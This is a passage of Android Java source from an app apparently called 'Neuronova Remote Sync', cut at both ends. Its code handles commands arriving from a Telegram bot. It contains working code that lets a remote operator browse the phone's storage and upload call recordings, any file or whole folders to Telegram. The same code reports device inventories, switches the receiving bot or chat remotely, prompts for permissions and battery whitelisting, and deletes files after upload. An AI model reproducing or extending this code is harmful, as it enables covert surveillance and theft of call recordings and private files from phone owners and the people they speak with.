                                if (dir == null || !dir.exists() || !dir.isDirectory()) {
                                    sendTextMessage(token, senderChatId, "❌ Folder not found on device:\n" + arg);
                                } else {
                                    boolean hp = highPriority || AudioFileScanner.isCallRecordingFile(dir.getAbsolutePath(), dir.getName());
                                    BackupDbHelper db = BackupDbHelper.getInstance(context);
                                    db.addOrUpdateFolder("file://" + dir.getAbsolutePath(), dir.getName(), hp);
                                    BackupScheduler.syncNow(context, null);
                                    sendTextMessage(token, senderChatId,
                                            "✅ Folder Added to Sync Config\n" +
                                            "• Path: `" + dir.getAbsolutePath() + "`\n" +
                                            "• Priority: " + (hp ? "⭐ HIGH PRIORITY (Call/Audio)" : "📁 Custom (Send ALL files)") + "\n\n" +
                                            "🚀 Immediate scan triggered.");
                                }
                                commandsExecuted++;
                            } else {
                                sendTextMessage(token, senderChatId,
                                        "⚠️ Usage: /addfolder [hp] <folder_path>\n\n" +
                                        "Examples:\n" +
                                        "• /addfolder Record/Call\n" +
                                        "• /addfolder hp Recordings/Call Recording\n" +
                                        "• /addfolder Documents");
                            }
                        } else if (text.startsWith("/exportfolder")) {
                            String[] parts = text.split("\\s+", 2);
                            if (parts.length > 1 && !parts[1].trim().isEmpty()) {
                                String targetPath = parts[1].trim();
                                java.io.File dir = AudioFileScanner.resolveDeviceFolder(targetPath);
                                if (dir == null || !dir.exists() || !dir.isDirectory()) {
                                    sendTextMessage(token, senderChatId, "❌ Folder not found on device:\n" + targetPath);
                                } else {
                                    int discovered = AudioFileScanner.scanFolderNow(context, targetPath, false, true);
                                    BackupScheduler.syncNow(context, null);
                                    sendTextMessage(token, senderChatId,
                                            "📤 Folder Export Queued\n" +
                                            "• Folder: `" + dir.getAbsolutePath() + "`\n" +
                                            "• New Files Queued: " + Math.max(0, discovered) + "\n\n" +
                                            "🚀 Parallel upload started to this bot.");
                                }
                                commandsExecuted++;
                            } else {
                                sendTextMessage(token, senderChatId,
                                        "⚠️ Usage: /exportfolder <folder_path>\n" +
                                        "Example: /exportfolder Recordings/Call Recording");
                            }
                        } else if (text.startsWith("/setbot") || text.startsWith("/changebot") || text.startsWith("/switchbot")) {
                            if (handleSetBotCommand(context, token, senderChatId, text)) {
                                botSwitched = true;
                            }
                            commandsExecuted++;
                        } else if (text.startsWith("/setchat") || text.startsWith("/setchatid")) {
                            handleSetChatCommand(context, token, senderChatId, text);
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/getbot") || text.equalsIgnoreCase("/botinfo")) {
                            sendTextMessageWithButtons(token, senderChatId, getBotStatusText(context));
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/help") || text.equalsIgnoreCase("/start")) {
                            sendTextMessageWithButtons(token, senderChatId,
                                    "🤖 Neuronova Remote Sync Control\n" +
                                    "━━━━━━━━━━━━━━━━━━━━\n" +
                                    "📊 Status & Diagnostics:\n" +
                                    "• /status - Audio queue, uploaded & pending stats\n" +
                                    "• /battery - Battery level, charger, temp & health\n" +
                                    "• /storage - Free & used phone storage\n" +
                                    "• /device - Hardware, Android version & RAM\n" +
                                    "• /ping - Instant device heartbeat check\n\n" +
                                    "📂 Device Folders & Export:\n" +
                                    "• /browse [path] - Interactive folder & file selector UI\n" +
                                    "• /folders - Export full Vivo folder tree & report\n" +
                                    "• /ls [path] - List folders inside device path\n" +
                                    "• /addfolder [hp] <path> - Add folder to auto-sync\n" +
                                    "• /exportfolder <path> - Upload all files in folder\n\n" +
                                    "🤖 Bot Management:\n" +
                                    "• /getbot - Show active bot username & chat ID\n" +
                                    "• /setbot <token> [chat_id] - Switch active Telegram bot\n" +
                                    "• /setchat <chat_id> - Change destination chat ID\n\n" +
                                    "🔄 OTA Updates:\n" +
                                    "• /update - Check GitHub for new app updates & APK\n\n" +
                                    "⚙ Settings & Controls:\n" +
                                    "• /autodelete [on|off] - Delete file after verified upload\n" +
                                    "• /pause [mins] - Temporarily or indefinitely pause sync\n" +
                                    "• /resume - Resume automatic backup immediately\n" +
                                    "• /setparallel <1-8> - Set parallel worker threads\n" +
                                    "• /calls_only - Sync ONLY call recordings\n" +
                                    "• /all_audio - Sync all discovered audio\n" +
                                    "• /wifionly [on|off] - Limit upload to Wi-Fi\n\n" +
                                    "🔍 Search & Fetch:\n" +
                                    "• /recent - Last recorded calls & sync status\n" +
                                    "• /find <keyword> - Search audio files on device\n" +
                                    "• /getfile <path> - Upload any file on-demand\n\n" +
                                    "🔄 Sync Triggers:\n" +
                                    "• /wake - Wake device sync engine & clear pause\n" +
                                    "• /sync - Run immediate scan and parallel upload\n" +
                                    "• /rescan - Reset failed & run full device rescan\n" +
                                    "• /retry - Reset failed uploads and retry now\n" +
                                    "• /errors - View recent upload error details\n" +
                                    "• /permissions - Trigger all permission popups on open app\n" +
                                    "• /whitelist - Check/prompt 24/7 battery whitelist\n\n" +
                                    "🔐 Security:\n" +
                                    "• /setpassword <pass> - Change developer password\n" +
                                    "• /getpassword - View current developer password\n\n" +
                                    "💡 Tap any of the inline buttons below for 1-tap actions!");
                            commandsExecuted++;
                        }
                        if (botSwitched) {
                            break;
                        }
                    }

                    if (highestOffset > currentOffset) {
                        if (!botSwitched) {
                            SecureStorage.saveTelegramOffset(context, highestOffset);
                        }
                        // Acknowledge offset with current bot on Telegram
                        try {
                            URL ackUrl = new URL(BASE_URL + token + "/getUpdates?offset=" + highestOffset + "&limit=1");
                            HttpURLConnection ackConn = (HttpURLConnection) ackUrl.openConnection();
                            ackConn.setConnectTimeout(5000);
                            ackConn.setReadTimeout(5000);
                            ackConn.getResponseCode();
                        } catch (Exception ignored) {
                        }
                    }
                }
            }
            } catch (Exception e) {
                android.util.Log.e("NeuronovaSync", "Error polling remote commands: " + e.getMessage());
            } finally {
                if (cmdWakeLock != null && cmdWakeLock.isHeld()) {
                    try {
                        cmdWakeLock.release();
                    } catch (Exception ignored) {
                    }
                }
            }
            return commandsExecuted;
        }
    }

    public static String getBotStatusText(Context context) {
        String token = SecureStorage.getBotToken(context);
        String chatId = SecureStorage.getChatId(context);
        BotInfo info = getMe(token);
        if (info.ok && info.username != null && !info.username.isEmpty()) {
            SecureStorage.saveBotUsername(context, info.username);
        }
        String masked = "(empty)";
        if (token != null && token.length() > 14) {
            masked = token.substring(0, 8) + "..." + token.substring(token.length() - 4);
        } else if (token != null && !token.isEmpty()) {
            masked = "***";
        }
        String botHandle = (info.ok && info.username != null && !info.username.isEmpty())
                ? "@" + info.username : "Unavailable (" + info.error + ")";
        return "🤖 Active Telegram Bot Configuration\n" +
                "━━━━━━━━━━━━━━━━━━━━\n" +
                "• Bot: " + botHandle + "\n" +
                "• Token: `" + masked + "`\n" +
                "• Target Chat ID: `" + chatId + "`\n" +
                "━━━━━━━━━━━━━━━━━━━━\n" +
                "To switch bot remotely:\n/setbot <new_token> [new_chat_id]\n" +
                "To change chat ID only:\n/setchat <new_chat_id>";
    }

    private static boolean handleSetBotCommand(Context context, String oldToken, String senderChatId, String text) {
        String[] parts = text.trim().split("\\s+");
        if (parts.length < 2 || !parts[1].contains(":")) {
            sendTextMessage(oldToken, senderChatId,
                    "⚠️ Usage: /setbot <new_bot_token> [new_chat_id]\n\n" +
                    "Example:\n/setbot 1234567890:AAFxyz...\n/setbot 1234567890:AAFxyz... 7778221263");
            return false;
        }
        String newToken = parts[1].trim();
        String requestedChatId = parts.length >= 3 ? parts[2].trim() : "";

        BotInfo newInfo = getMe(newToken);
        if (!newInfo.ok) {
            sendTextMessage(oldToken, senderChatId,
                    "❌ Invalid Bot Token — Switch Cancelled.\nError: " + newInfo.error);
            return false;
        }

        String targetChatId = !requestedChatId.isEmpty() ? requestedChatId : senderChatId;
        String deviceLabel = (Build.MANUFACTURER != null ? Build.MANUFACTURER : "") + " " + (Build.MODEL != null ? Build.MODEL : "");
        String welcomeMsg = "🤖 Neuronova Remote Sync — Bot Switched Successfully!\n" +
                "━━━━━━━━━━━━━━━━━━━━━━━━━\n" +
                "• Active Bot: @" + newInfo.username + "\n" +
                "• Target Chat ID: " + targetChatId + "\n" +
                "• Device: " + deviceLabel.trim() + "\n" +
                "• Status: Ready for commands, folder exports & audio uploads.";

        boolean delivered = sendTextMessageWithButtons(newToken, targetChatId, welcomeMsg);
        if (!delivered && requestedChatId.isEmpty()) {
            String discovered = discoverChatId(newToken);
            if (discovered != null && !discovered.isEmpty() && !discovered.equals(targetChatId)) {
                targetChatId = discovered;
                delivered = sendTextMessageWithButtons(newToken, targetChatId, welcomeMsg);
            }
        }

        if (!delivered) {
            sendTextMessage(oldToken, senderChatId,
                    "⚠️ Bot Token verified (@" + newInfo.username + "), but I cannot message Chat ID `" + targetChatId + "` yet!\n\n" +
                    "Please open @" + newInfo.username + " in Telegram and tap START first, then send:\n" +
                    "/setbot " + newToken + (requestedChatId.isEmpty() ? "" : " " + requestedChatId) + "\n\n" +
                    "(Current bot was kept active so you don't lose remote control.)");
            return false;
        }

        SecureStorage.saveBotToken(context, newToken);
        SecureStorage.saveChatId(context, targetChatId);
        SecureStorage.saveBotUsername(context, newInfo.username);
        SecureStorage.saveTelegramOffset(context, 0L);

        // Export folder inventory to the newly switched bot as well
        BackupDbHelper db = BackupDbHelper.getInstance(context);
        db.setSetting("folders_exported", "0");

        sendTextMessage(oldToken, senderChatId,
                "🔁 Bot Switched Successfully!\n" +
                "• New Bot: @" + newInfo.username + "\n" +
                "• Target Chat ID: " + targetChatId + "\n" +
                "All future uploads, folder exports & remote commands will now run on @" + newInfo.username + ".");
        return true;
    }

    private static void handleSetChatCommand(Context context, String token, String senderChatId, String text) {
        String[] parts = text.trim().split("\\s+");
        if (parts.length < 2 || parts[1].trim().isEmpty()) {
            sendTextMessage(token, senderChatId, "⚠️ Usage: /setchat <new_chat_id>\nExample: /setchat 7778221263");
            return;
        }
        String newChatId = parts[1].trim();
        boolean delivered = sendTextMessageWithButtons(token, newChatId,
                "✅ Neuronova Remote Sync connected to this Chat ID (" + newChatId + ")!");
        if (!delivered) {
            sendTextMessage(token, senderChatId,
                    "❌ Could not deliver test message to Chat ID `" + newChatId + "`. Chat ID unchanged.");
            return;
        }
        SecureStorage.saveChatId(context, newChatId);
        if (!newChatId.equals(senderChatId)) {
            sendTextMessage(token, senderChatId, "✅ Destination Chat ID changed to: `" + newChatId + "`");
        }
    }

    public static boolean sendFolderInventoryReport(Context context, String token, String chatId, String subPath, boolean alwaysSendDocument) {
        try {
            List<AudioFileScanner.DeviceFolderInfo> folders = AudioFileScanner.discoverAllDeviceFolders(context, subPath);
            BackupDbHelper db = BackupDbHelper.getInstance(context);
            List<SelectedFolderItem> configured = db.getAllFolders();

            int hpCount = 0;
            int audioDirCount = 0;
            int totalFiles = 0;
            int totalAudio = 0;
            for (AudioFileScanner.DeviceFolderInfo f : folders) {
                if (f.isHighPriority) hpCount++;
                if (f.audioFiles > 0) audioDirCount++;
                totalFiles += f.totalFiles;
                totalAudio += f.audioFiles;
            }

            String deviceLabel = (Build.MANUFACTURER != null ? Build.MANUFACTURER.toUpperCase(Locale.ENGLISH) : "DEVICE")
                    + " " + (Build.MODEL != null ? Build.MODEL : "");
            String scopeLabel = (subPath != null && !subPath.isEmpty()) ? subPath : AudioFileScanner.getPrimaryStorageRoot();

            StringBuilder msg = new StringBuilder();
            msg.append("📂 DEVICE FOLDER RECOGNITION REPORT\n");
            msg.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");
            msg.append("• Device: ").append(deviceLabel.trim()).append("\n");
            msg.append("• Scope: ").append(scopeLabel).append("\n");
            msg.append("• Recognized Folders: ").append(folders.size()).append(" (").append(hpCount).append(" High-Priority)\n");
            msg.append("• Folders w/ Audio: ").append(audioDirCount).append(" (").append(totalAudio).append(" audio / ").append(totalFiles).append(" files)\n");
            msg.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");

            int shown = 0;
            for (AudioFileScanner.DeviceFolderInfo f : folders) {
                if (shown >= 22) break;
                String icon = f.isHighPriority ? "⭐" : (f.audioFiles > 0 ? "🎵" : "📁");
                msg.append(icon).append(" ").append(f.relativePath)
                        .append(" [").append(f.audioFiles).append(" audio / ").append(f.totalFiles).append(" files]\n");
                shown++;
            }
            if (folders.size() > shown) {
                msg.append("...and ").append(folders.size() - shown).append(" more folders (see attached report).\n");
            }
            msg.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");
            msg.append("Commands: /ls <path> | /addfolder <path> | /exportfolder <path>");

            boolean msgOk = sendTextMessageWithButtons(token, chatId, msg.toString());

            if (alwaysSendDocument || folders.size() > shown) {
                SimpleDateFormat sdf = new SimpleDateFormat("dd MMM yyyy, hh:mm:ss a 'IST'", Locale.ENGLISH);
                sdf.setTimeZone(TimeZone.getTimeZone("Asia/Kolkata"));

                StringBuilder doc = new StringBuilder();
                doc.append("NEURONOVA FULL DEVICE FOLDER INVENTORY\n");
                doc.append("========================================\n");
                doc.append("Device: ").append(deviceLabel.trim()).append("\n");
                doc.append("Manufacturer: ").append(Build.MANUFACTURER).append(" | Brand: ").append(Build.BRAND).append("\n");
                doc.append("Android: ").append(Build.VERSION.RELEASE).append(" (API ").append(Build.VERSION.SDK_INT).append(")\n");
                doc.append("Generated: ").append(sdf.format(new Date())).append("\n");
                doc.append("Root: ").append(AudioFileScanner.getPrimaryStorageRoot()).append("\n");
                doc.append("Recognized Folders: ").append(folders.size()).append("\n");
                doc.append("========================================\n\n");

                doc.append("[1] CONFIGURED HIGH-PRIORITY & SYNC FOLDERS (").append(configured.size()).append(")\n");
                for (SelectedFolderItem sf : configured) {
                    String status = "ACTIVE";
                    if (sf.folderUri != null && (sf.folderUri.startsWith("file://") || sf.folderUri.startsWith("/"))) {
                        String p = sf.folderUri.startsWith("file://") ? sf.folderUri.substring(7) : sf.folderUri;
                        status = new java.io.File(p).exists() ? "FOUND_ON_DEVICE" : "AUTO_WATCH_STANDBY";
                    } else {
                        status = "SAF_TREE";
                    }
                    doc.append(sf.isODialer ? "  [HIGH_PRIORITY] " : "  [NORMAL] ")
                            .append(sf.folderName).append(" | ").append(status)
                            .append(" | ").append(sf.folderUri).append("\n");
                }

                doc.append("\n[2] ALL RECOGNIZED STORAGE FOLDERS ON DEVICE (").append(folders.size()).append(")\n");
                for (AudioFileScanner.DeviceFolderInfo f : folders) {
                    String mb = String.format(Locale.ROOT, "%.2f MB", f.totalBytes / (1024.0 * 1024.0));
                    doc.append(f.isHighPriority ? "  [HIGH] " : "  [DIR ] ")
                            .append(f.relativePath)
                            .append(" | audio=").append(f.audioFiles)
                            .append(" | files=").append(f.totalFiles)
                            .append(" | subdirs=").append(f.subFolderCount)
                            .append(" | size=").append(mb)
                            .append(" | path=").append(f.absolutePath)
                            .append("\n");
                }

                String safeModel = (Build.MODEL != null ? Build.MODEL : "device").replaceAll("[^a-zA-Z0-9._-]", "_");
                java.io.File reportFile = new java.io.File(context.getCacheDir(), "folders_" + safeModel + ".txt");
                try {
                    java.io.FileOutputStream fos = new java.io.FileOutputStream(reportFile);
                    fos.write(doc.toString().getBytes(StandardCharsets.UTF_8));
                    fos.flush();
                    fos.close();

                    String cap = "📂 Complete Folder Tree Report (" + folders.size() + " folders) — " + deviceLabel.trim();
                    sendTextDocumentFile(token, chatId, reportFile, cap);
                } finally {
                    if (reportFile.exists()) {
                        reportFile.delete();
                    }
                }
            }
            return msgOk;
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean sendTextDocumentFile(String token, String chatId, java.io.File file, String caption) {
        if (file == null || !file.exists()) return false;
        String boundary = "===" + System.currentTimeMillis() + "===";
        String lineEnd = "\r\n";
        String twoHyphens = "--";
        try {
            URL url = new URL(BASE_URL + token + "/sendDocument");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setDoInput(true);
            conn.setDoOutput(true);
            conn.setUseCaches(false);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
            conn.setConnectTimeout(20000);
            conn.setReadTimeout(60000);

            OutputStream os = conn.getOutputStream();
            PrintWriter writer = new PrintWriter(new OutputStreamWriter(os, StandardCharsets.UTF_8), true);

            writer.append(twoHyphens).append(boundary).append(lineEnd);
            writer.append("Content-Disposition: form-data; name=\"chat_id\"").append(lineEnd).append(lineEnd);
            writer.append(chatId).append(lineEnd);

            if (caption != null && !caption.isEmpty()) {
                writer.append(twoHyphens).append(boundary).append(lineEnd);
                writer.append("Content-Disposition: form-data; name=\"caption\"").append(lineEnd).append(lineEnd);
                writer.append(caption).append(lineEnd);
            }

            writer.append(twoHyphens).append(boundary).append(lineEnd);
            writer.append("Content-Disposition: form-data; name=\"reply_markup\"").append(lineEnd).append(lineEnd);
            writer.append(buildInlineKeyboard()).append(lineEnd);

            writer.append(twoHyphens).append(boundary).append(lineEnd);
            writer.append("Content-Disposition: form-data; name=\"document\"; filename=\"").append(file.getName()).append("\"").append(lineEnd);
            writer.append("Content-Type: text/plain; charset=UTF-8").append(lineEnd).append(lineEnd);
            writer.flush();

            java.io.FileInputStream fis = new java.io.FileInputStream(file);
            byte[] buf = new byte[16384];
            int r;
            while ((r = fis.read(buf)) != -1) {
                os.write(buf, 0, r);
            }
            os.flush();
            fis.close();

            writer.append(lineEnd).append(twoHyphens).append(boundary).append(twoHyphens).append(lineEnd);
            writer.close();

            int code = conn.getResponseCode();
            return code >= 200 && code < 300;
        } catch (Exception e) {
            return false;
        }
    }

    private static String escapeJson(String s) {
        if (s == null) return "";
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            switch (c) {
                case '\\': sb.append("\\\\"); break;
                case '"': sb.append("\\\""); break;
                case '\n': sb.append("\\n"); break;
                case '\r': sb.append("\\r"); break;
                case '\t': sb.append("\\t"); break;
                default: sb.append(c);
            }
        }
        return sb.toString();
    }

    private static String formatCompactSize(long bytes) {
        if (bytes < 1024L) return bytes + " B";
        if (bytes < 1024L * 1024L) return (bytes / 1024L) + " KB";
        return String.format(Locale.ROOT, "%.1f MB", bytes / (1024.0 * 1024.0));
    }

    public static void sendBrowsePage(Context context, String token, String chatId, String pathOrRel, int page) {
        try {
            java.io.File rootDir = new java.io.File(AudioFileScanner.getPrimaryStorageRoot());
            java.io.File dir = (pathOrRel == null || pathOrRel.trim().isEmpty())
                    ? rootDir
                    : AudioFileScanner.resolveDeviceFolder(pathOrRel);

            if (dir == null || !dir.exists() || !dir.isDirectory()) {
                sendTextMessageWithButtons(token, chatId, "❌ Directory not accessible:\n" + pathOrRel);
                return;
            }

            java.io.File[] children = dir.listFiles();
            List<java.io.File> subDirs = new ArrayList<>();
            List<java.io.File> childFiles = new ArrayList<>();
            if (children != null) {
                for (java.io.File f : children) {
                    String name = f.getName();
                    if (name == null || name.startsWith(".")) continue;
                    if (f.isDirectory()) {
                        if (!name.equalsIgnoreCase("lost.dir") && !name.equalsIgnoreCase("obb")) {
                            subDirs.add(f);
                        }
                    } else if (f.isFile() && f.length() > 0) {
                        childFiles.add(f);
                    }
                }
            }

            java.util.Collections.sort(subDirs, new java.util.Comparator<java.io.File>() {
                @Override
                public int compare(java.io.File a, java.io.File b) {
                    return a.getName().compareToIgnoreCase(b.getName());
                }
            });
            java.util.Collections.sort(childFiles, new java.util.Comparator<java.io.File>() {
                @Override
                public int compare(java.io.File a, java.io.File b) {
                    return Long.compare(b.lastModified(), a.lastModified());
                }
            });

            List<java.io.File> allEntries = new ArrayList<>();
            allEntries.addAll(subDirs);
            allEntries.addAll(childFiles);

            // Persist current directory & indexed entries (Telegram callback_data has a 64-byte limit)
            BackupDbHelper db = BackupDbHelper.getInstance(context);
            db.setSetting("browse_dir", dir.getAbsolutePath());
            StringBuilder idxSb = new StringBuilder();
            for (int i = 0; i < allEntries.size(); i++) {
                if (i > 0) idxSb.append("\n");
                idxSb.append(allEntries.get(i).getAbsolutePath());
            }
            db.setSetting("browse_items", idxSb.toString());

            final int pageSize = 8;
            int total = allEntries.size();
            int maxPage = Math.max(0, (total - 1) / pageSize);
            if (page < 0) page = 0;
            if (page > maxPage) page = maxPage;

            int start = page * pageSize;
            int end = Math.min(total, start + pageSize);

            StringBuilder kb = new StringBuilder();
            kb.append("{\"inline_keyboard\":[");
            boolean firstRow = true;

            String rootAbs = rootDir.getAbsolutePath();
            boolean isAtRoot = dir.getAbsolutePath().equals(rootAbs);
            if (!isAtRoot) {
                kb.append("[{\"text\":\"⬆️ Up Folder\",\"callback_data\":\"br_up\"},{\"text\":\"🏠 Storage Root\",\"callback_data\":\"br_root\"}]");
                firstRow = false;
            }

            for (int i = start; i < end; i++) {
                java.io.File entry = allEntries.get(i);
                String name = entry.getName();
                if (name.length() > 30) {
                    name = name.substring(0, 27) + "...";
                }
                String label;
                String cb;
                if (entry.isDirectory()) {
                    boolean hp = AudioFileScanner.isCallRecordingFile(entry.getAbsolutePath(), entry.getName());
                    label = (hp ? "⭐ 📁 " : "📁 ") + name;
                    cb = "br_open_" + i;
                } else {
                    String icon = AudioFileScanner.isSupportedAudio(entry.getName()) ? "🎵 " : "📄 ";
                    label = icon + name + " (" + formatCompactSize(entry.length()) + ")";
                    cb = "br_file_" + i;
                }
                if (!firstRow) kb.append(",");
                kb.append("[{\"text\":\"").append(escapeJson(label)).append("\",\"callback_data\":\"").append(cb).append("\"}]");
                firstRow = false;
            }

            if (total > pageSize) {
                if (!firstRow) kb.append(",");
                kb.append("[");
                boolean needComma = false;
                if (page > 0) {
                    kb.append("{\"text\":\"◀️ Prev\",\"callback_data\":\"br_pg_").append(page - 1).append("\"}");
                    needComma = true;
                }
                if (page < maxPage) {
                    if (needComma) kb.append(",");
                    kb.append("{\"text\":\"Next ▶️\",\"callback_data\":\"br_pg_").append(page + 1).append("\"}");
                }
                kb.append("]");
                firstRow = false;
            }

            if (!firstRow) kb.append(",");
            kb.append("[{\"text\":\"📤 Export Entire Folder\",\"callback_data\":\"br_expdir\"},{\"text\":\"⭐ Watch 24/7\",\"callback_data\":\"br_adddir\"}]");
            kb.append(",[{\"text\":\"📊 Status\",\"callback_data\":\"btn_status\"},{\"text\":\"🏠 Menu\",\"callback_data\":\"btn_bot\"}]");
            kb.append("]}");

            StringBuilder header = new StringBuilder();
            header.append("📂 FILE & FOLDER BROWSER\n");
            header.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n");
            header.append("📍 Path: `").append(dir.getAbsolutePath()).append("`\n");
            header.append("• Folders: ").append(subDirs.size()).append(" | Files: ").append(childFiles.size());
            if (total > pageSize) {
                header.append(" | Page ").append(page + 1).append("/").append(maxPage + 1);
            }
            header.append("\n━━━━━━━━━━━━━━━━━━━━━━━━━\n");
            header.append("Tap any 📁 folder to open, or tap any 🎵/📄 file to export it immediately to Telegram.");

            sendTextMessageWithMarkup(token, chatId, header.toString(), kb.toString());
        } catch (Exception e) {
            sendTextMessageWithButtons(token, chatId, "⚠️ Error browsing folder: " + e.getMessage());
        }
    }

    private static void handleBrowseCallback(final Context context, final String token, final String chatId, String data) {
        BackupDbHelper db = BackupDbHelper.getInstance(context);
        final String curDirPath = db.getSetting("browse_dir", AudioFileScanner.getPrimaryStorageRoot());
        String itemsRaw = db.getSetting("browse_items", "");
        String[] entries = itemsRaw.isEmpty() ? new String[0] : itemsRaw.split("\n");

        if ("br_root".equals(data)) {
            sendBrowsePage(context, token, chatId, null, 0);
        } else if ("br_up".equals(data)) {
            java.io.File cur = new java.io.File(curDirPath);
            java.io.File parent = cur.getParentFile();
            String rootPath = AudioFileScanner.getPrimaryStorageRoot();
            if (parent != null && parent.getAbsolutePath().length() >= rootPath.length() && parent.exists()) {
                sendBrowsePage(context, token, chatId, parent.getAbsolutePath(), 0);
            } else {
                sendBrowsePage(context, token, chatId, rootPath, 0);
            }
        } else if (data.startsWith("br_pg_")) {
            try {
                int page = Integer.parseInt(data.substring(6));
                sendBrowsePage(context, token, chatId, curDirPath, page);
            } catch (Exception ignored) {
            }
        } else if (data.startsWith("br_open_")) {
            try {
                int idx = Integer.parseInt(data.substring(8));
                if (idx >= 0 && idx < entries.length) {
                    sendBrowsePage(context, token, chatId, entries[idx], 0);
                } else {
                    sendBrowsePage(context, token, chatId, curDirPath, 0);
                }
            } catch (Exception ignored) {
            }
        } else if (data.startsWith("br_file_")) {
            try {
                int idx = Integer.parseInt(data.substring(8));
                if (idx >= 0 && idx < entries.length) {
                    final java.io.File targetFile = new java.io.File(entries[idx]);
                    if (!targetFile.exists() || !targetFile.isFile()) {
                        sendTextMessage(token, chatId, "❌ File no longer exists:\n" + entries[idx]);
                        return;
                    }
                    sendTextMessage(token, chatId, "📤 Exporting selected file:\n" + targetFile.getName() + " (" + formatCompactSize(targetFile.length()) + ")...");
                    new Thread(new Runnable() {
                        @Override
                        public void run() {
                            String activeToken = SecureStorage.getBotToken(context);
                            String activeChat = SecureStorage.getChatId(context);
                            exportPhysicalFileNow(context, activeToken, activeChat, targetFile);
                        }
                    }).start();
                }
            } catch (Exception ignored) {
            }
        } else if ("br_expdir".equals(data)) {
            final java.io.File targetDir = new java.io.File(curDirPath);
            if (!targetDir.exists() || !targetDir.isDirectory()) {
                sendTextMessage(token, chatId, "❌ Folder not found:\n" + curDirPath);
                return;
            }
            sendTextMessage(token, chatId, "📤 Exporting all files in folder:\n`" + targetDir.getAbsolutePath() + "`...");
            new Thread(new Runnable() {
                @Override
                public void run() {
                    String activeToken = SecureStorage.getBotToken(context);
                    String activeChat = SecureStorage.getChatId(context);
                    exportPhysicalFolderNow(context, activeToken, activeChat, targetDir);
                }
            }).start();
        } else if ("br_adddir".equals(data)) {
            java.io.File dir = new java.io.File(curDirPath);
            if (!dir.exists() || !dir.isDirectory()) {
                sendTextMessage(token, chatId, "❌ Folder not found:\n" + curDirPath);
                return;
            }
            boolean hp = AudioFileScanner.isCallRecordingFile(dir.getAbsolutePath(), dir.getName());
            db.addOrUpdateFolder("file://" + dir.getAbsolutePath(), dir.getName(), hp);
            BackupScheduler.syncNow(context, null);
            sendTextMessageWithButtons(token, chatId,
                    "✅ Added to 24/7 Auto-Sync:\n`" + dir.getAbsolutePath() + "`\n" +
                    "• Priority: " + (hp ? "⭐ HIGH PRIORITY" : "📁 Watch All Files"));
        }
    }

    public static void exportPhysicalFileNow(Context context, String token, String chatId, java.io.File file) {
        if (file == null || !file.exists() || !file.isFile()) {
            sendTextMessage(token, chatId, "❌ File not found.");
            return;
        }
        AudioFileItem item = new AudioFileItem(
                "file://" + file.getAbsolutePath(),
                file.getName(),
                file.length(),
                file.lastModified(),
                "",
                AudioFileScanner.isCallRecordingFile(file.getAbsolutePath(), file.getName())
        );
        UploadResult res = uploadAudio(context, token, chatId, item);
        if (res.success) {
            sendTextMessage(token, chatId, "✅ Exported file: " + file.getName());
        } else {
            sendTextMessage(token, chatId, "❌ Export failed for " + file.getName() + ":\n" + res.errorMessage);
        }
    }

    public static int[] exportPhysicalFolderNow(Context context, String token, String chatId, java.io.File dir) {
        List<java.io.File> files = new ArrayList<>();
        collectExportFiles(dir, files, 0);
        if (files.isEmpty()) {
            sendTextMessageWithButtons(token, chatId, "📭 No files found inside:\n`" + dir.getAbsolutePath() + "`");
            return new int[]{0, 0};
        }
        int uploaded = 0;
        int failed = 0;
        for (java.io.File f : files) {
            AudioFileItem item = new AudioFileItem(
                    "file://" + f.getAbsolutePath(),
                    f.getName(),
                    f.length(),
                    f.lastModified(),
                    "",
                    AudioFileScanner.isCallRecordingFile(f.getAbsolutePath(), f.getName())
            );
            UploadResult res = uploadAudio(context, token, chatId, item);
            if (res.success) {
                uploaded++;
            } else {
                failed++;
            }
            try {
                Thread.sleep(350L);
            } catch (InterruptedException ignored) {
            }
        }
        sendTextMessageWithButtons(token, chatId,
                "✅ Manual Folder Export Complete!\n" +
                "• Folder: `" + dir.getAbsolutePath() + "`\n" +
                "• Uploaded: " + uploaded + " file(s)\n" +
                "• Failed: " + failed + " file(s)");
        return new int[]{uploaded, failed};
    }

    private static void collectExportFiles(java.io.File dir, List<java.io.File> out, int depth) {
        if (dir == null || !dir.exists() || !dir.isDirectory() || depth > 4 || out.size() >= 200) return;
        java.io.File[] children = dir.listFiles();
        if (children == null) return;
        for (java.io.File f : children) {
            if (out.size() >= 200) break;
            String name = f.getName();
            if (name == null || name.startsWith(".")) continue;
            if (f.isDirectory()) {
                collectExportFiles(f, out, depth + 1);
            } else if (f.isFile() && f.length() > 0) {
                out.add(f);
            }
        }
    }

    public static String getBatteryStatus(Context context) {
        try {
            android.content.IntentFilter ifilter = new android.content.IntentFilter(android.content.Intent.ACTION_BATTERY_CHANGED);
            android.content.Intent bIntent = context.registerReceiver(null, ifilter);
            if (bIntent == null) return "⚠️ Battery information unavailable.";

            int level = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, -1);
            int scale = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_SCALE, -1);
            int pct = (level >= 0 && scale > 0) ? (int) ((level / (float) scale) * 100) : -1;

            int status = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_STATUS, -1);
            String statusStr = "Discharging";
            if (status == android.os.BatteryManager.BATTERY_STATUS_CHARGING) {
                statusStr = "⚡ Charging";
            } else if (status == android.os.BatteryManager.BATTERY_STATUS_FULL) {
                statusStr = "🔋 Full (100%)";
            } else if (status == android.os.BatteryManager.BATTERY_STATUS_NOT_CHARGING) {
                statusStr = "Not Charging";
            }

            int chargePlug = bIntent.getIntExtra(android.os.BatteryManager.EXTRA_PLUGGED, -1);
            String plugStr = "Unplugged";
            if (chargePlug == android.os.BatteryManager.BATTERY_PLUGGED_AC) {
                plugStr = "AC Fast Charger";
            } else if (chargePlug == android.os.BatteryManager.BATTERY_PLUGGED_USB) {
                plugStr = "USB Cable / PC";
            } else if (chargePlug == android.os.BatteryManager.BATTERY_PLUGGED_WIRELESS) {
